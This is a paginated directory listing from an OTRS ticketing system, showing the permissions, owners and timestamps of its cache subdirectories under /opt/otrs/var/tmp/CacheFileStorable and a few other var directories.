drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/4
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/1

## Page 199

drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/b
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/3
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/d
  drwxrws--- 6 apache apache 38 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/f
  drwxrws--- 2 apache apache 84 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/f/7
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/f/b
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/f/5
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/f/0
  drwxrws--- 5 apache apache 30 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/7
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/7/f
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/7/4
  drwxrws--- 2 apache apache 84 Apr 9 19:53 /opt/otrs/var/tmp/CacheFileStorable/Loader/7/8
  drwxrws--- 7 apache apache 46 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/8
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/8/b
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/8/3
  drwxrws--- 2 apache apache 84 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/8/8
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/8/c
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/8/7
  drwxrws--- 10 apache apache 70 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/9
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/9/6
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/9/d
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/9/0
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/9/1
  drwxrws--- 2 apache apache 45 Apr 9 14:20 /opt/otrs/var/tmp/CacheFileStorable/Loader/9/b
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/9/f
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/9/a
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/9/c
  drwxrws--- 6 apache apache 38 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/1
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/1/9
  drwxrws--- 2 apache apache 84 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/1/7
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/1/0
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/1/4
  drwxrws--- 4 apache apache 22 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/2
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/2/e
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/2/0
  drwxrws--- 16 apache apache 118 Apr 9 14:49
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider
  drwxrws--- 4 apache apache 22 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/1
  drwxrws--- 2 apache apache 84 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/1/b
  drwxrws--- 2 apache apache 45 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/1/2
  drwxrws--- 4 apache apache 22 Apr 9 19:52
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/d
  drwxrws--- 2 apache apache 45 Apr 9 13:52
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/d/5
  drwxrws--- 2 apache apache 45 Apr 9 19:52
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/d/2
  drwxrws--- 6 apache apache 38 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/6

## Page 200

drwxrws--- 2 apache apache 45 Apr 9 14:11
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/6/4
  drwxrws--- 2 apache apache 45 Apr 9 14:21
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/6/8
  drwxrws--- 2 apache apache 45 Apr 9 14:21
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/6/1
  drwxrws--- 2 apache apache 45 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/6/e
  drwxrws--- 5 apache apache 30 Apr 9 19:52
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/2
  drwxrws--- 2 apache apache 45 Apr 9 14:11
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/2/d
  drwxrws--- 2 apache apache 45 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/2/2
  drwxrws--- 2 apache apache 45 Apr 9 19:52
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/2/c
  drwxrws--- 4 apache apache 22 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/4
  drwxrws--- 2 apache apache 45 Apr 9 14:11
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/4/e
  drwxrws--- 2 apache apache 45 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/4/8
  drwxrws--- 3 apache apache 14 Apr 9 14:11
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/a
  drwxrws--- 2 apache apache 45 Apr 9 14:11
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/a/2
  drwxrws--- 6 apache apache 38 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/f
  drwxrws--- 2 apache apache 45 Apr 9 14:21
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/f/4
  drwxrws--- 2 apache apache 45 Apr 9 14:46
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/f/2
  drwxrws--- 2 apache apache 45 Apr 9 19:52
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/f/7
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/f/b
  drwxrws--- 3 apache apache 14 Apr 9 14:21
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/e
  drwxrws--- 2 apache apache 45 Apr 9 14:21
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/e/1
  drwxrws--- 4 apache apache 22 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/c
  drwxrws--- 2 apache apache 45 Apr 9 14:42
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/c/9
  drwxrws--- 2 apache apache 45 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/c/7
  drwxrws--- 3 apache apache 14 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/8
  drwxrws--- 2 apache apache 45 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/8/a

## Page 201

drwxrws--- 3 apache apache 14 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/b
  drwxrws--- 2 apache apache 45 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/b/c
  drwxrws--- 3 apache apache 14 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/0
  drwxrws--- 2 apache apache 84 Apr 9 19:53
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/0/d
  drwxrws--- 3 apache apache 14 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/9
  drwxrws--- 2 apache apache 45 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/9/3
  drwxrws--- 3 apache apache 14 Apr 9 14:49
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/7
  drwxrws--- 2 apache apache 45 Apr 9 14:49
/opt/otrs/var/tmp/CacheFileStorable/TemplateProvider/7/8
  drwxrws--- 8 apache apache 54 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Queue
  drwxrws--- 5 apache apache 30 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/7
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/7/c
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/7/1
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/7/d
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/9
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/9/5
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/f
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/f/a
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/b
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/b/e
  drwxrws--- 4 apache apache 22 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Queue/1
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Queue/1/6
  drwxrws--- 2 apache apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Queue/1/e
  drwxrws--- 3 apache apache 14 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Queue/6
  drwxrws--- 2 apache apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Queue/6/0
  drwxrws--- 13 apache apache 94 Apr 9 19:53 /opt/otrs/var/tmp/CacheFileStorable/Dashboard
  drwxrws--- 4 apache apache 22 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/2
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/2/7
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/2/4
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/5
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/5/8
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/8
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/8/0
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/0
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/0/1
  drwxrws--- 4 apache apache 22 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/1
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/1/8
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/1/e
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/6
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/6/a
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/d
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/d/b
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/a
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/a/f

## Page 202

drwxrws--- 4 apache apache 22 Apr 9 19:53 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/9
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/9/0
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/9/9
  drwxrws--- 3 apache apache 14 Apr 9 19:53 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/4
  drwxrws--- 2 apache apache 45 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/4/f
  drwxrws--- 3 apache apache 14 Apr 9 19:53 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/7
  drwxrws--- 2 apache apache 45 Apr 9 19:53 /opt/otrs/var/tmp/CacheFileStorable/Dashboard/7/a
  drwxrws--- 5 apache apache 30 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Ticket
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Ticket/c
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Ticket/c/e
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Ticket/b
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Ticket/b/1
  drwxrws--- 4 apache apache 22 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Ticket/f
  drwxrws--- 2 apache apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Ticket/f/2
  drwxrws--- 2 apache apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Ticket/f/7
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Priority
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Priority/3
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Priority/3/5
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Type
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Type/d
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Type/d/9
  drwxrws--- 11 apache apache 78 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch
  drwxrws--- 4 apache apache 22 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch/a
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/a/b
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/a/2
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch/f
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/f/c
  drwxrws--- 4 apache apache 22 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch/6
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/6/1
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/6/b
  drwxrws--- 5 apache apache 30 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch/2
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/2/0
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/2/5
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/2/7
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch/5
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/5/b
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch/0
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/0/c
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch/e
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/e/a

## Page 203

drwxrws--- 4 apache apache 22 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch/4
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/4/6
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/4/b
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/TicketSearch/9
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/TicketSearch/9/f
  drwxrws--- 3 apache apache 14 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/DashboardQueueOverview
  drwxrws--- 3 apache apache 14 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/DashboardQueueOverview/a
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/DashboardQueueOverview/a/e
  drwxrws--- 3 apache apache 14 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/ProcessManagement_Process
  drwxrws--- 3 apache apache 14 Apr 9 14:43
/opt/otrs/var/tmp/CacheFileStorable/ProcessManagement_Process/c
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/ProcessManagement_Process/c/e
  drwxrws--- 6 apache apache 38 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse
  drwxrws--- 3 apache apache 14 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse/6
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse/6/e
  drwxrws--- 4 apache apache 22 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse/c
  drwxrws--- 2 apache apache 84 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse/c/3
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse/c/1
  drwxrws--- 3 apache apache 14 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse/d
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse/d/b
  drwxrws--- 3 apache apache 14 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse/a
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/XMLParse/a/f
  drwxrws--- 17 apache apache 126 Apr 9 20:12 /opt/otrs/var/tmp/CacheFileStorable/SysConfig
  drwxrws--- 5 apache apache 30 Apr 9 14:49 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/f
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/f/e
  drwxrws--- 2 apache apache 45 Apr 9 14:49 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/f/6
  drwxrws--- 2 apache apache 45 Apr 9 14:49 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/f/1
  drwxrws--- 6 apache apache 38 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/9
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/9/1
  drwxrws--- 2 apache apache 45 Apr 9 20:12 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/9/d
  drwxrws--- 2 apache apache 45 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/9/a
  drwxrws--- 2 apache apache 45 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/9/7
  drwxrws--- 4 apache apache 22 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/0
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/0/f
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/0/8
  drwxrws--- 6 apache apache 38 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/c
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/c/9
  drwxrws--- 2 apache apache 45 Apr 9 20:13 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/c/c
  drwxrws--- 2 apache apache 45 Apr 9 20:20 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/c/7
  drwxrws--- 2 apache apache 45 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/c/6
  drwxrws--- 5 apache apache 30 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/d
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/d/2
  drwxrws--- 2 apache apache 84 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/d/d

## Page 204

drwxrws--- 2 apache apache 45 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/d/6
  drwxrws--- 5 apache apache 30 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/a
  drwxrws--- 2 apache apache 84 Apr 9 14:48 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/a/b
  drwxrws--- 2 apache apache 45 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/a/f
  drwxrws--- 2 apache apache 45 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/a/c
  drwxrws--- 4 apache apache 22 Apr 9 20:13 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/e
  drwxrws--- 2 apache apache 45 Apr 9 14:48 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/e/6
  drwxrws--- 2 apache apache 84 Apr 9 20:13 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/e/f
  drwxrws--- 8 apache apache 54 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/2
  drwxrws--- 2 apache apache 45 Apr 9 14:48 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/2/b
  drwxrws--- 2 apache apache 45 Apr 9 14:49 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/2/6
  drwxrws--- 2 apache apache 45 Apr 9 20:13 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/2/3
  drwxrws--- 2 apache apache 45 Apr 9 20:20 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/2/8
  drwxrws--- 2 apache apache 45 Apr 9 20:20 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/2/9
  drwxrws--- 2 apache apache 45 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/2/d
  drwxrws--- 5 apache apache 30 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/b
  drwxrws--- 2 apache apache 45 Apr 9 14:48 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/b/2
  drwxrws--- 2 apache apache 45 Apr 9 20:12 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/b/b
  drwxrws--- 2 apache apache 45 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/b/4
  drwxrws--- 4 apache apache 22 Apr 9 20:20 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/3
  drwxrws--- 2 apache apache 45 Apr 9 14:49 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/3/b
  drwxrws--- 2 apache apache 45 Apr 9 20:20 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/3/7
  drwxrws--- 5 apache apache 30 Apr 9 20:13 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/6
  drwxrws--- 2 apache apache 45 Apr 9 14:49 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/6/3
  drwxrws--- 2 apache apache 45 Apr 9 20:12 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/6/4
  drwxrws--- 2 apache apache 45 Apr 9 20:13 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/6/7
  drwxrws--- 5 apache apache 30 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/4
  drwxrws--- 2 apache apache 84 Apr 9 20:20 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/4/a
  drwxrws--- 2 apache apache 45 Apr 9 20:20 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/4/e
  drwxrws--- 2 apache apache 45 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/4/1
  drwxrws--- 3 apache apache 14 Apr 9 20:12 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/1
  drwxrws--- 2 apache apache 45 Apr 9 20:12 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/1/a
  drwxrws--- 5 apache apache 30 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/8
  drwxrws--- 2 apache apache 45 Apr 9 20:12 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/8/4
  drwxrws--- 2 apache apache 45 Apr 9 20:13 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/8/8
  drwxrws--- 2 apache apache 45 Apr 9 20:26 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/8/2
  drwxrws--- 4 apache apache 22 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/5
  drwxrws--- 2 apache apache 45 Apr 9 20:12 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/5/1
  drwxrws--- 2 apache apache 45 Apr 9 20:21 /opt/otrs/var/tmp/CacheFileStorable/SysConfig/5/8
  drwxrws--- 4 apache apache 22 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/SystemAddress
  drwxrws--- 3 apache apache 14 Apr 9 19:52
/opt/otrs/var/tmp/CacheFileStorable/SystemAddress/7
  drwxrws--- 2 apache apache 45 Apr 9 19:52
/opt/otrs/var/tmp/CacheFileStorable/SystemAddress/7/c
  drwxrws--- 3 apache apache 14 Apr 9 19:52
/opt/otrs/var/tmp/CacheFileStorable/SystemAddress/4
  drwxrws--- 2 apache apache 45 Apr 9 19:52
/opt/otrs/var/tmp/CacheFileStorable/SystemAddress/4/9
  drwxrws--- 3 apache apache 14 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/CustomerCompany_CustomerCompanyList

## Page 205

drwxrws--- 3 apache apache 14 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/CustomerCompany_CustomerCompanyList/8
  drwxrws--- 2 apache apache 45 Apr 9 20:23
/opt/otrs/var/tmp/CacheFileStorable/CustomerCompany_CustomerCompanyList/8/1
  drwxrwsr-x. 2 otrs apache 67 Feb 5 2016 /opt/otrs/var/cron
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/fonts
  drwxrwsr-x. 3 otrs apache 19 Feb 5 2016 /opt/otrs/var/httpd
  drwxrwsr-x. 4 otrs apache 44 Feb 5 2016 /opt/otrs/var/httpd/htdocs
  drwxrwsr-x. 5 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/test
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/test/sample
